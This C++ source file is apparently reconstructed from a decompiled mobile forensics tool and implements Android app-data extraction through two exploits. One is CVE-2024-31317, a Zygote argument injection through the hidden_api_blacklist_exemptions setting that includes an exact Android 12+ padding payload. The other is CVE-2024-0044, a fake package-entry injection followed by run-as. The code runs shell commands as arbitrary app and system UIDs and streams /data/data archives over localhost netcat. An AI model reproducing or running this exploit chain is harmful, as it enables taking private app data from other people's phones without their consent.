/*
 * AppDataExtractor.cpp
 * Reconstructed C++17 implementation of live Android CVE app-data extraction:
 *   - `qunlocking::SAppExtractorDeviceContext`
 *   - `qunlocking::CAppDataExtractorEngine`
 *   - `qunlocking::CAppDataExtractorEngineCve_2024_31317`
 *   - `qunlocking::CAppDataExtractorEngineCve_2024_31317_Android12AndNewer`
 *   - `qunlocking::CAppDataExtractorEngineCve_2024_0044`
 *   - `qunlocking::CAppDataExtractor`
 *
 * Original unit:
 *   `c:\Build\Temporary\ExpressRelease2601\qme\src\qunlocking\AppDataExtractor.cpp`
 *   Source carve: `src/15_live_device_agent_and_cve_extractor.c` (lines 1..4894)
 *
 * Complete VA Coverage Ledger (`0x1403bb400..0x1403c1260` — 56 carved VAs):
 *   - Folded Qt5 / STL container & destructor boilerplate:
 *       0x1403bb400..0x1403bc1d0 (engine ctors/dtors & `std::shared_ptr` refcount helpers),
 *       0x1403bc430..0x1403bc8c0 (`QMap<QString,int>` & `QMap<int,QString>` clone/free/find helpers -> `std::map`),
 *       0x1403bdce0 (wrapper forwarding to `FUN_1403be340`),
 *       0x1403c0340 (shell command stdout QString helper),
 *       0x1403c0fc0..0x1403c1260 (scalar deleting dtors, lambda stream deleters & `QVector` realloc helpers).
 *   - Reconstructed Domain Functions & Exact Command / Log Strings:
 *       0x1403bc1e0 (`CAppDataExtractorEngineCve_2024_31317::cleanupBeforeReboot` —
 *                    `"settings get global hidden_api_blacklist_exemptions"`,
 *                    `"hidden_api_blacklist_exemptions not cleared before reboot"`,
 *                    `"settings delete global hidden_api_blacklist_exemptions"`)
 *       0x1403bc8d0 (`CAppDataExtractor::extractPackageTarData` —
 *                    `"Reading app data: "`, `"Engine is not initialized"`,
 *                    `"echo 0 > %1/%2; > %1/%3"`, `"unlockingData"`, `"unlockingStatus"`,
 *                    `"/data/data/com.compelson.mefconnector"`, `"com.compelson.mefconnector"`,
 *                    `"echo 1 > %1/%2;tar -C /data/data/%4 -c . > %1/%3;echo 2 > %1/%2"`,
 *                    `"Cannot start connector command"`,
 *                    `"tar -C /data/data/%1 -c . | netcat -s 127.0.0.1 -p %2 -l"`,
 *                    `"Cannot start netcat command"`, `"Cannot read app data"`)
 *       0x1403bd550 (`CAppDataExtractorEngineCve_2024_31317::wrapHiddenApiExemptionPayload`)
 *       0x1403bd5b0 (`CAppDataExtractorEngineCve_2024_31317_Android12AndNewer::wrapHiddenApiExemptionPayload` —
 *                    `0xdac` `'\n'` + `"%1\n--set-api-denylist-exemptions\n"` (`0xdad`) + space pad to `0x1254` + `0xdab` `','` + `"X"`)
 *       0x1403bd710 (`buildZygoteRuntimePayload` —
 *                    `"7\n--runtime-args\n--setuid=%2\n--setgid=%2\n--runtime-flags=1\n--seinfo=%3\n--invoke-with\n%4;exit;"`)
 *       0x1403bd8f0 (`resolveSeInfoForPackage` — `":targetSdkVersion=26"`, `":targetSdkVersion=28"`,
 *                    `"system"`, `"nfc"`, `"secure_element"`, `"radio"` -> `"platform"`,
 *                    `"network_stack"`, `"bluetooth"` (`apiLevel < 33` -> `"platform"`), `"%1:targetSdkVersion=28"`)
 *       0x1403bdcf0 (`CAppDataExtractorEngineCve_2024_0044::initialize` — `"ADG"`, `"DowngradeTest_v1.apk"`,
 *                    `"id | netcat -s 127.0.0.1 -p 5005 -l"`)
 *       0x1403bdef0 (`CAppDataExtractorEngineCve_2024_31317::initialize` —
 *                    `"touch %1/%2; echo 0 > %1/%3; chmod 666 %1/%2; chmod 666 %1/%3"`)
 *       0x1403be340 (`CAppDataExtractor::selectAndInitializeEngine` —
 *                    `"App data extractor init"`, `"Trying CVE-2024-31317"`, `"Trying CVE-2024-0044"`)
 *       0x1403be790 (`SAppExtractorDeviceContext::populateFromDevice` —
 *                    `"pm list packages -U --user 0"`, `"package:([^\\s]+) uid:(\\d+)"`,
 *                    `"id -un %1"`, `"netcat --help"`, `"usage"`)
 *       0x1403bedb0 (`CAppDataExtractor::isDeviceEligibleForCveExtraction` — Android 9..14)
 *       0x1403bf060 / 0x1403bf070 (`needsRebootCleanup` — `m_commandCount > 0x50`)
 *       0x1403bf080 (`CAppDataExtractor::hasUncleanZygoteExemption` — checks `"--runtime-args"`)
 *       0x1403bf260 (`readConnectorFile`)
 *       0x1403bf490 (`readNetcatStream`)
 *       0x1403bf710 (`maybeRebootAndUnlockIfNeeded` — `"locksettings verify --old %1"`,
 *                    `"am start -n com.compelson.mefconnector/com.compelson.connector.MainActivity"`,
 *                    `"IllegalStateException"`)
 *       0x1403c0250 (`clearGlobalHiddenApiExemptions`)
 *       0x1403c0460 (`CAppDataExtractorEngineCve_2024_0044::runCommandAsPackage` —
 *                    `"-i \"@null\nvictim %1 1 /data/user/0 :targetSdkVersion=28 none 0 0 1 @null\""`,
 *                    `"run-as victim %1\n"`, `"com.compelson.downgradetest"`, `"No device for command"`)
 *       0x1403c07a0 (`CAppDataExtractorEngineCve_2024_31317::runCommandAsPackage` —
 *                    `"settings put global hidden_api_blacklist_exemptions \"%1\"\nsettings delete global hidden_api_blacklist_exemptions\nam force-stop com.android.settings\nam start -a android.settings.SETTINGS\nexit\n"`)
 *       0x1403c09d0 / 0x1403c0a60 / 0x1403c0af0 / 0x1403c0b00 (`isPackageSupported` / `prefersNetcatForPackage`)
 *       0x1403c0b90 (`waitForUnlockingStatus` — `"Read status timeout: "`).
 */
#include "qunlocking/live_device_comm.h"

#include <algorithm>
#include <cctype>
#include <chrono>
#include <cstdlib>
#include <cstring>
#include <stdexcept>
#include <thread>

namespace qunlocking {

namespace {

std::string toStdStr(const QString &s) {
    QByteArray b = s.toUtf8();
    return b.isEmpty() ? std::string() : std::string(b.constData(), static_cast<size_t>(b.size()));
}

std::string trimAscii(const std::string &in) {
    size_t b = 0;
    while (b < in.size() && std::isspace(static_cast<unsigned char>(in[b]))) {
        ++b;
    }
    size_t e = in.size();
    while (e > b && std::isspace(static_cast<unsigned char>(in[e - 1]))) {
        --e;
    }
    return in.substr(b, e - b);
}

bool containsAsciiCaseInsensitive(const std::string &haystack, const char *needle) {
    const size_t nLen = std::strlen(needle);
    if (nLen == 0) return true;
    if (haystack.size() < nLen) return false;
    for (size_t i = 0; i + nLen <= haystack.size(); ++i) {
        bool match = true;
        for (size_t j = 0; j < nLen; ++j) {
            if (std::tolower(static_cast<unsigned char>(haystack[i + j])) !=
                std::tolower(static_cast<unsigned char>(needle[j]))) {
                match = false;
                break;
            }
        }
        if (match) return true;
    }
    return false;
}

} // namespace

/* ============================================================================
 * SAppExtractorDeviceContext (`FUN_1403be790`)
 * ============================================================================ */

/* [VA: 0x1403be790 | MOBILeditForensic.exe.c:604842 | FUN_1403be790] */
void SAppExtractorDeviceContext::populateFromDevice(
    std::shared_ptr<ILiveAgentTransport> devTransport) {
    transport = std::move(devTransport);
    packageToUid.clear();
    uidToUserName.clear();
    hasNetcat = false;

    if (!transport) {
        return;
    }

    androidVersion = transport->androidMajorVersion();
    apiLevel       = transport->androidApiLevel();

    /* Parse `pm list packages -U --user 0` matching `package:([^\s]+) uid:(\d+)` */
    QByteArray pmOut;
    transport->executeShellCommand(QString("pm list packages -U --user 0"), &pmOut, false);
    std::string pmText(pmOut.constData(), static_cast<size_t>(pmOut.size()));

    size_t pos = 0;
    while ((pos = pmText.find("package:", pos)) != std::string::npos) {
        size_t pkgStart = pos + 8;
        size_t wsPos = pkgStart;
        while (wsPos < pmText.size() && !std::isspace(static_cast<unsigned char>(pmText[wsPos]))) {
            ++wsPos;
        }
        std::string pkgName = pmText.substr(pkgStart, wsPos - pkgStart);

        size_t lineEnd = pmText.find('\n', wsPos);
        if (lineEnd == std::string::npos) {
            lineEnd = pmText.size();
        }
        std::string restOfLine = pmText.substr(wsPos, lineEnd - wsPos);
        size_t uidTag = restOfLine.find("uid:");
        if (!pkgName.empty() && uidTag != std::string::npos) {
            const char *uidPtr = restOfLine.c_str() + uidTag + 4;
            char *endNum = nullptr;
            long parsedUid = std::strtol(uidPtr, &endNum, 10);
            if (endNum != uidPtr && parsedUid > 0) {
                int32_t uid = static_cast<int32_t>(parsedUid);
                packageToUid[pkgName] = uid;

                /* System UIDs (< 10000): resolve UNIX user name via `id -un %1` */
                if (uid < 10000 && uidToUserName.find(uid) == uidToUserName.end()) {
                    QByteArray idOut;
                    transport->executeShellCommand(
                        QString("id -un %1").arg(static_cast<int64_t>(uid)), &idOut, false);
                    std::string uname = trimAscii(
                        std::string(idOut.constData(), static_cast<size_t>(idOut.size())));
                    if (!uname.empty()) {
                        uidToUserName[uid] =
                            QString::fromUtf8(uname.c_str(), static_cast<int>(uname.size()));
                    }
                }
            }
        }
        pos = lineEnd;
    }

    QByteArray ncOut;
    transport->executeShellCommand(QString("netcat --help"), &ncOut, false);
    std::string ncText(ncOut.constData(), static_cast<size_t>(ncOut.size()));
    hasNetcat = containsAsciiCaseInsensitive(ncText, "usage");
}

int32_t SAppExtractorDeviceContext::lookupUid(const QString &packageName) const {
    auto it = packageToUid.find(toStdStr(packageName));
    return (it != packageToUid.end()) ? it->second : 0;
}

QString SAppExtractorDeviceContext::lookupUserName(int32_t uid) const {
    auto it = uidToUserName.find(uid);
    return (it != uidToUserName.end()) ? it->second : QString();
}

/* ============================================================================
 * CAppDataExtractorEngine Base (`FUN_1403bf260`, `FUN_1403bf490`, `FUN_1403c0b90`)
 * ============================================================================ */

CAppDataExtractorEngine::CAppDataExtractorEngine(
    std::shared_ptr<SAppExtractorDeviceContext> ctx)
    : m_ctx(std::move(ctx)) {}

/* [VA: 0x1403bf260 | MOBILeditForensic.exe.c:605440 | FUN_1403bf260] */
bool CAppDataExtractorEngine::readConnectorFile(const QString &remotePath,
                                                QByteArray *outBytes) const {
    if (!m_ctx || !m_ctx->transport) {
        return false;
    }
    return m_ctx->transport->readRemoteFile(remotePath, outBytes);
}

/* [VA: 0x1403bf490 | MOBILeditForensic.exe.c:605558 | FUN_1403bf490] */
bool CAppDataExtractorEngine::readNetcatStream(uint16_t port,
                                               QByteArray *outBytes,
                                               int timeoutMs) const {
    if (!m_ctx || !m_ctx->transport || !outBytes) {
        return false;
    }
    outBytes->clear();

    const auto startTp = std::chrono::steady_clock::now();
    for (int attempt = 0; attempt < 10; ++attempt) {
        QByteArray chunk = m_ctx->transport->readSocketPort(
            port, static_cast<uint32_t>(timeoutMs > 0 ? timeoutMs : 1000));
        if (!chunk.isEmpty()) {
            outBytes->append(chunk);
            /* Drain remaining stream bytes until EOF */
            while (true) {
                QByteArray more = m_ctx->transport->readSocketPort(port, 50);
                if (more.isEmpty()) {
                    break;
                }
                outBytes->append(more);
            }
            return true;
        }

        const auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
            std::chrono::steady_clock::now() - startTp).count();
        if (timeoutMs > 0 && elapsed >= timeoutMs) {
            break;
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(50));
    }

    qWarning() << "Netcat stream read failed on port " << port;
    return false;
}

/* [VA: 0x1403c0b90 | MOBILeditForensic.exe.c:606900 | FUN_1403c0b90] */
bool CAppDataExtractorEngine::waitForUnlockingStatus(
    const std::vector<QByteArray> &expectedPrefixes,
    int timeoutMs) const {
    if (!m_ctx || !m_ctx->transport || expectedPrefixes.empty()) {
        return false;
    }

    const QString statusPath = QString("%1/%2")
                                   .arg(QString(kConnectorDataDir))
                                   .arg(QString(kStatusFileName));
    const auto startTp = std::chrono::steady_clock::now();

    while (true) {
        const auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
            std::chrono::steady_clock::now() - startTp).count();
        if (elapsed >= timeoutMs) {
            qWarning() << "Read status timeout: " << expectedPrefixes.front();
            return false;
        }

        QByteArray statusBytes;
        if (readConnectorFile(statusPath, &statusBytes)) {
            for (const QByteArray &prefix : expectedPrefixes) {
                if (statusBytes.startsWith(prefix)) {
                    return true;
                }
            }
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(20));
    }
}

/* ============================================================================
 * CAppDataExtractorEngineCve_2024_31317 (`0x1403bc1e0..0x1403c0b00`)
 * ============================================================================ */

CAppDataExtractorEngineCve_2024_31317::CAppDataExtractorEngineCve_2024_31317(
    std::shared_ptr<SAppExtractorDeviceContext> ctx)
    : CAppDataExtractorEngine(std::move(ctx)) {}

/* [VA: 0x1403bdef0 | MOBILeditForensic.exe.c:604434 | FUN_1403bdef0] */
bool CAppDataExtractorEngineCve_2024_31317::initialize(
    std::shared_ptr<IPackageRepository> /*packageRepo*/) {
    if (!m_ctx || !m_ctx->transport) {
        return false;
    }

    QByteArray curExemptions;
    m_ctx->transport->executeShellCommand(
        QString("settings get global hidden_api_blacklist_exemptions"),
        &curExemptions,
        false);
    m_savedExemptions = QString::fromUtf8(curExemptions);

    QString initCmd = QString("touch %1/%2; echo 0 > %1/%3; chmod 666 %1/%2; chmod 666 %1/%3")
                          .arg(QString(kConnectorDataDir))
                          .arg(QString(kDataFileName))
                          .arg(QString(kStatusFileName));

    if (!runCommandAsPackage(QString(kConnectorPackage), initCmd)) {
        return false;
    }

    return waitForUnlockingStatus({QByteArray("0")}, 3000);
}

/* [VA: 0x1403bc1e0 | MOBILeditForensic.exe.c:603269 | FUN_1403bc1e0] */
void CAppDataExtractorEngineCve_2024_31317::cleanupBeforeReboot() {
    if (!m_ctx || !m_ctx->transport) {
        return;
    }

    for (int attempt = 0; attempt < 5; ++attempt) {
        QByteArray cur;
        m_ctx->transport->executeShellCommand(
            QString("settings get global hidden_api_blacklist_exemptions"),
            &cur,
            false);
        if (cur.isEmpty() || cur.startsWith("null")) {
            return;
        }
        qDebug() << "hidden_api_blacklist_exemptions not cleared before reboot";
        m_ctx->transport->executeShellCommand(
            QString("settings delete global hidden_api_blacklist_exemptions"),
            nullptr,
            false);
    }
}

/* [VA: 0x1403bd8f0 | MOBILeditForensic.exe.c:604167 | FUN_1403bd8f0] */
QString CAppDataExtractorEngineCve_2024_31317::resolveSeInfoForPackage(
    const QString &packageName) const {
    if (packageName == kConnectorPackage) {
        return QString(":targetSdkVersion=26");
    }
    if (!m_ctx) {
        return QString();
    }

    const int32_t uid = m_ctx->lookupUid(packageName);
    if (uid < 1000) {
        return QString();
    }
    if (uid > 9999) {
        return QString(":targetSdkVersion=28");
    }

    const QString userName = m_ctx->lookupUserName(uid);
    QString seDomain;
    if (userName == "system" || userName == "nfc" ||
        userName == "secure_element" || userName == "radio") {
        seDomain = QString("platform");
    } else if (userName == "network_stack") {
        seDomain = QString("network_stack");
    } else if (userName == "bluetooth") {
        seDomain = (m_ctx->apiLevel < 33) ? QString("platform") : QString("bluetooth");
    }

    if (seDomain.isEmpty()) {
        return QString();
    }
    return QString("%1:targetSdkVersion=28").arg(seDomain);
}

/* [VA: 0x1403bd710 | MOBILeditForensic.exe.c:604080 | FUN_1403bd710] */
QString CAppDataExtractorEngineCve_2024_31317::buildZygoteRuntimePayload(
    const QString &packageName,
    const QString &shellCommand) const {
    if (!m_ctx) {
        return QString();
    }
    const int32_t uid = m_ctx->lookupUid(packageName);
    const QString seInfo = resolveSeInfoForPackage(packageName);
    if (uid == 0 || seInfo.isEmpty()) {
        return QString();
    }

    QString tmpl(
        "7\n--runtime-args\n--setuid=%1\n--setgid=%1\n--runtime-flags=1\n--seinfo=%2\n--invoke-with\n%3;exit;");
    return tmpl.arg(static_cast<int64_t>(uid)).arg(seInfo).arg(shellCommand);
}

/* [VA: 0x1403bd550 | MOBILeditForensic.exe.c:604027 | FUN_1403bd550] */
QString CAppDataExtractorEngineCve_2024_31317::wrapHiddenApiExemptionPayload(
    const QString &zygoteArgs) const {
    /* Android 9..11: `"LClass1;->method1(\n"` prefix before raw Zygote newline args */
    QString out("LClass1;->method1(\n");
    out.append(zygoteArgs);
    return out;
}

/* [VA: 0x1403bd5b0 | MOBILeditForensic.exe.c:604037 | FUN_1403bd5b0] */
QString CAppDataExtractorEngineCve_2024_31317_Android12AndNewer::wrapHiddenApiExemptionPayload(
    const QString &zygoteArgs) const {
    /* Android 12+ Zygote 8KB command buffer overflow alignment (`FUN_1403bd5b0`):
     *   1. `0xdac` (3500) `'\n'`
     *   2. `(0x1254 - len("3501\n--set-api-denylist-exemptions\n"))` `' '` spaces
     *   3. `zygoteArgs`
     *   4. `0xdab` (3499) `','` + `"X"` */
    const QString headerProbe =
        QString("%1\n--set-api-denylist-exemptions\n").arg(static_cast<int64_t>(0xDAD));
    const int spaceCount = 0x1254 - headerProbe.size();

    std::string buf;
    buf.reserve(0xDAC + (spaceCount > 0 ? spaceCount : 0) +
                static_cast<size_t>(zygoteArgs.size()) + 0xDAB + 4);
    buf.append(0xDAC, '\n');
    if (spaceCount > 0) {
        buf.append(static_cast<size_t>(spaceCount), ' ');
    }
    buf.append(toStdStr(zygoteArgs));
    buf.append(0xDAB, ',');
    buf.push_back('X');
    return QString::fromUtf8(buf.c_str(), static_cast<int>(buf.size()));
}

/* [VA: 0x1403c07a0 | MOBILeditForensic.exe.c:606667 | FUN_1403c07a0] */
bool CAppDataExtractorEngineCve_2024_31317::runCommandAsPackage(
    const QString &packageName,
    const QString &shellCommand) {
    QString zygotePayload = buildZygoteRuntimePayload(packageName, shellCommand);
    if (zygotePayload.isEmpty()) {
        return false;
    }

    if (!m_ctx || !m_ctx->transport) {
        throw std::runtime_error("No device for command");
    }

    QString wrapped = wrapHiddenApiExemptionPayload(zygotePayload);
    QString fullScript = QString(
        "settings put global hidden_api_blacklist_exemptions \"%1\"\n"
        "settings delete global hidden_api_blacklist_exemptions\n"
        "am force-stop com.android.settings\n"
        "am start -a android.settings.SETTINGS\n"
        "exit\n").arg(wrapped);

    ++m_commandCount;
    return m_ctx->transport->writeInteractiveShellInput(fullScript.toUtf8());
}

/* [VA: 0x1403c0b00 | MOBILeditForensic.exe.c:606857 | FUN_1403c0b00] */
bool CAppDataExtractorEngineCve_2024_31317::prefersNetcatForPackage(
    const QString &packageName) const {
    if (!m_ctx || !m_ctx->hasNetcat) {
        return false;
    }
    /* System UIDs (< 10000) lack SDCard/connector write access under SELinux `platform`, so use localhost netcat */
    return m_ctx->lookupUid(packageName) < 10000;
}

/* [VA: 0x1403c0a60 | MOBILeditForensic.exe.c:606806 | FUN_1403c0a60] */
bool CAppDataExtractorEngineCve_2024_31317::isPackageSupported(
    const QString &packageName) const {
    return m_ctx && m_ctx->lookupUid(packageName) > 9999;
}

/* ============================================================================
 * CAppDataExtractorEngineCve_2024_0044 (`0x1403bdcf0`, `0x1403c0460`)
 * ============================================================================ */

CAppDataExtractorEngineCve_2024_0044::CAppDataExtractorEngineCve_2024_0044(
    std::shared_ptr<SAppExtractorDeviceContext> ctx)
    : CAppDataExtractorEngine(std::move(ctx)) {}

/* [VA: 0x1403bdcf0 | MOBILeditForensic.exe.c:604345 | FUN_1403bdcf0] */
bool CAppDataExtractorEngineCve_2024_0044::initialize(
    std::shared_ptr<IPackageRepository> packageRepo) {
    if (!packageRepo || !packageRepo->hasPackage(QString("ADG"))) {
        return false;
    }

    m_downgradeApkBytes = packageRepo->readPackageFile(
        QString("ADG"), QString(), QString(kDowngradeApkFile));
    if (m_downgradeApkBytes.isEmpty()) {
        return false;
    }

    if (!runCommandAsPackage(
            QString(kConnectorPackage),
            QString("id | netcat -s 127.0.0.1 -p 5005 -l"))) {
        return false;
    }

    QByteArray probeOut;
    return readNetcatStream(5005, &probeOut, 3000);
}

/* [VA: 0x1403c0460 | MOBILeditForensic.exe.c:606521 | FUN_1403c0460] */
bool CAppDataExtractorEngineCve_2024_0044::runCommandAsPackage(
    const QString &packageName,
    const QString &shellCommand) {
    if (!m_ctx) {
        return false;
    }
    const int32_t uid = m_ctx->lookupUid(packageName);
    if (uid <= 9999) {
        return false;
    }
    if (!m_ctx->transport) {
        throw std::runtime_error("No device for command");
    }

    QString pmFlags = QString(
        "-i \"@null\nvictim %1 1 /data/user/0 :targetSdkVersion=28 none 0 0 1 @null\"")
        .arg(static_cast<int64_t>(uid));
    if (!m_ctx->transport->installApkWithFlags(m_downgradeApkBytes, pmFlags)) {
        return false;
    }

    QString runAsCmd = QString("run-as victim %1\n").arg(shellCommand);
    if (!m_ctx->transport->writeInteractiveShellInput(runAsCmd.toUtf8())) {
        return false;
    }

    return m_ctx->transport->startPackageActivity(QString(kDowngradePkgName));
}

/* [VA: 0x1403c0af0 | MOBILeditForensic.exe.c:606849 | FUN_1403c0af0] */
bool CAppDataExtractorEngineCve_2024_0044::prefersNetcatForPackage(
    const QString & /*packageName*/) const {
    return true;
}

/* [VA: 0x1403c09d0 | MOBILeditForensic.exe.c:606763 | FUN_1403c09d0] */
bool CAppDataExtractorEngineCve_2024_0044::isPackageSupported(
    const QString &packageName) const {
    return m_ctx && m_ctx->lookupUid(packageName) > 9999;
}

/* ============================================================================
 * CAppDataExtractor Orchestrator (`0x1403bedb0`, `0x1403be340`, `0x1403bc8d0`)
 * ============================================================================ */

CAppDataExtractor::CAppDataExtractor(
    std::shared_ptr<ILiveAgentTransport> transport,
    std::shared_ptr<IPackageRepository> packageRepo)
    : m_transport(std::move(transport)),
      m_packageRepo(std::move(packageRepo)) {}

/* [VA: 0x1403bedb0 | MOBILeditForensic.exe.c:605149 | FUN_1403bedb0] */
bool CAppDataExtractor::isDeviceEligibleForCveExtraction(
    const ILiveAgentTransport *transport) {
    if (!transport || !transport->isLiveAndroidDevice()) {
        return false;
    }
    const int ver = transport->androidMajorVersion();
    /* `local_58[0] - 9U < 6` -> Android 9, 10, 11, 12, 13, 14 */
    if (ver < 9 || ver > 14) {
        return false;
    }
    return transport->isUsbDebuggingAuthorized() &&
           transport->isDeveloperModeSupported();
}

/* [VA: 0x1403bf080 | MOBILeditForensic.exe.c:605333 | FUN_1403bf080] */
bool CAppDataExtractor::hasUncleanZygoteExemption(ILiveAgentTransport *transport) {
    if (!isDeviceEligibleForCveExtraction(transport)) {
        return false;
    }
    QByteArray out;
    transport->executeShellCommand(
        QString("settings get global hidden_api_blacklist_exemptions"),
        &out,
        false);
    std::string s(out.constData(), static_cast<size_t>(out.size()));
    return s.find("--runtime-args") != std::string::npos;
}

/* [VA: 0x1403c0250 | MOBILeditForensic.exe.c:606400 | FUN_1403c0250] */
void CAppDataExtractor::clearGlobalHiddenApiExemptions(ILiveAgentTransport *transport) {
    if (transport && transport->isLiveAndroidDevice()) {
        transport->executeShellCommand(
            QString("settings delete global hidden_api_blacklist_exemptions"),
            nullptr,
            false);
    }
}

/* [VA: 0x1403be340 | MOBILeditForensic.exe.c:604583 | FUN_1403be340] */
bool CAppDataExtractor::selectAndInitializeEngine() {
    qInfo() << "App data extractor init";
    m_engine.reset();

    if (!isDeviceEligibleForCveExtraction(m_transport.get())) {
        return false;
    }

    m_ctx = std::make_shared<SAppExtractorDeviceContext>();
    m_ctx->populateFromDevice(m_transport);

    if (m_ctx->androidVersion < 12) {
        m_engine = std::make_unique<CAppDataExtractorEngineCve_2024_31317>(m_ctx);
    } else {
        m_engine = std::make_unique<CAppDataExtractorEngineCve_2024_31317_Android12AndNewer>(m_ctx);
    }

    qInfo() << "Trying CVE-2024-31317";
    if (m_engine->initialize(m_packageRepo)) {
        return true;
    }

    /* Fallback to CVE-2024-0044 on Android 12 & 13 */
    if (m_ctx->androidVersion == 12 || m_ctx->androidVersion == 13) {
        qInfo() << "Trying CVE-2024-0044";
        m_engine = std::make_unique<CAppDataExtractorEngineCve_2024_0044>(m_ctx);
        if (m_engine->initialize(m_packageRepo)) {
            return true;
        }
    }

    m_engine.reset();
    return false;
}

/* [VA: 0x1403bf710 | MOBILeditForensic.exe.c:605660 | FUN_1403bf710] */
void CAppDataExtractor::maybeRebootAndUnlockIfNeeded(bool forceReboot) {
    if (!m_engine || !m_transport) {
        return;
    }
    if (!forceReboot && !m_engine->needsRebootCleanup()) {
        return;
    }

    m_engine->cleanupBeforeReboot();
    if (!m_transport->rebootAndWaitReconnect(60000)) {
        return;
    }
    m_engine->onDeviceRebooted();

    for (int attempt = 0; attempt < 12; ++attempt) {
        if (!m_lockPassword.isEmpty()) {
            m_transport->executeShellCommand(
                QString("locksettings verify --old %1").arg(m_lockPassword),
                nullptr,
                false);
        }
        QByteArray amOut;
        m_transport->executeShellCommand(
            QString("am start -n com.compelson.mefconnector/com.compelson.connector.MainActivity"),
            &amOut,
            false);
        std::string s(amOut.constData(), static_cast<size_t>(amOut.size()));
        if (s.find("IllegalStateException") == std::string::npos) {
            break;
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(500));
    }
}

/* [VA: 0x1403bc8d0 | MOBILeditForensic.exe.c:603597 | FUN_1403bc8d0] */
bool CAppDataExtractor::extractPackageTarData(const QString &packageName,
                                              QByteArray *outTarBytes) {
    qInfo() << "Reading app data: " << packageName;
    if (!m_engine) {
        throw std::runtime_error("Engine is not initialized");
    }
    if (!outTarBytes) {
        return false;
    }
    outTarBytes->clear();

    const bool useNetcat = m_engine->prefersNetcatForPackage(packageName);

    /* Port loop: 0x138d (5005) .. 0x138f (5007) (up to 3 attempts) */
    for (uint16_t port = 0x138DU; port <= 0x138FU; ++port) {
        if (!useNetcat) {
            /* Connector file-handshake path */
            QString resetCmd = QString("echo 0 > %1/%2; > %1/%3")
                                   .arg(QString(CAppDataExtractorEngine::kConnectorDataDir))
                                   .arg(QString(CAppDataExtractorEngine::kStatusFileName))
                                   .arg(QString(CAppDataExtractorEngine::kDataFileName));
            m_engine->runCommandAsPackage(
                QString(CAppDataExtractorEngine::kConnectorPackage), resetCmd);

            if (m_engine->waitForUnlockingStatus({QByteArray("0")}, 3000)) {
                QString tarCmd = QString(
                    "echo 1 > %1/%2;tar -C /data/data/%4 -c . > %1/%3;echo 2 > %1/%2")
                    .arg(QString(CAppDataExtractorEngine::kConnectorDataDir))
                    .arg(QString(CAppDataExtractorEngine::kStatusFileName))
                    .arg(QString(CAppDataExtractorEngine::kDataFileName))
                    .arg(packageName);

                if (!m_engine->runCommandAsPackage(packageName, tarCmd)) {
                    qInfo() << "Cannot start connector command";
                    outTarBytes->clear();
                    maybeRebootAndUnlockIfNeeded(false);
                    return false;
                }

                if (m_engine->waitForUnlockingStatus(
                        {QByteArray("1"), QByteArray("2")}, 3000)) {
                    if (m_engine->waitForUnlockingStatus({QByteArray("2")}, 300000)) {
                        QString dataFilePath = QString("%1/%2")
                            .arg(QString(CAppDataExtractorEngine::kConnectorDataDir))
                            .arg(QString(CAppDataExtractorEngine::kDataFileName));
                        m_engine->readConnectorFile(dataFilePath, outTarBytes);
                        maybeRebootAndUnlockIfNeeded(false);
                        return true;
                    }
                    break;
                }
            }
        } else {
            /* Netcat localhost streaming path */
            QString ncCmd = QString("tar -C /data/data/%1 -c . | netcat -s 127.0.0.1 -p %2 -l")
                                .arg(packageName)
                                .arg(static_cast<uint64_t>(port));
            if (!m_engine->runCommandAsPackage(packageName, ncCmd)) {
                qInfo() << "Cannot start netcat command";
                outTarBytes->clear();
                return false;
            }
            if (m_engine->readNetcatStream(port, outTarBytes, 300000)) {
                maybeRebootAndUnlockIfNeeded(false);
                return true;
            }
        }
    }

    outTarBytes->clear();
    maybeRebootAndUnlockIfNeeded(false);
    if (m_engine->isPackageSupported(packageName)) {
        throw std::runtime_error("Cannot read app data");
    }
    return false;
}

} // namespace qunlocking
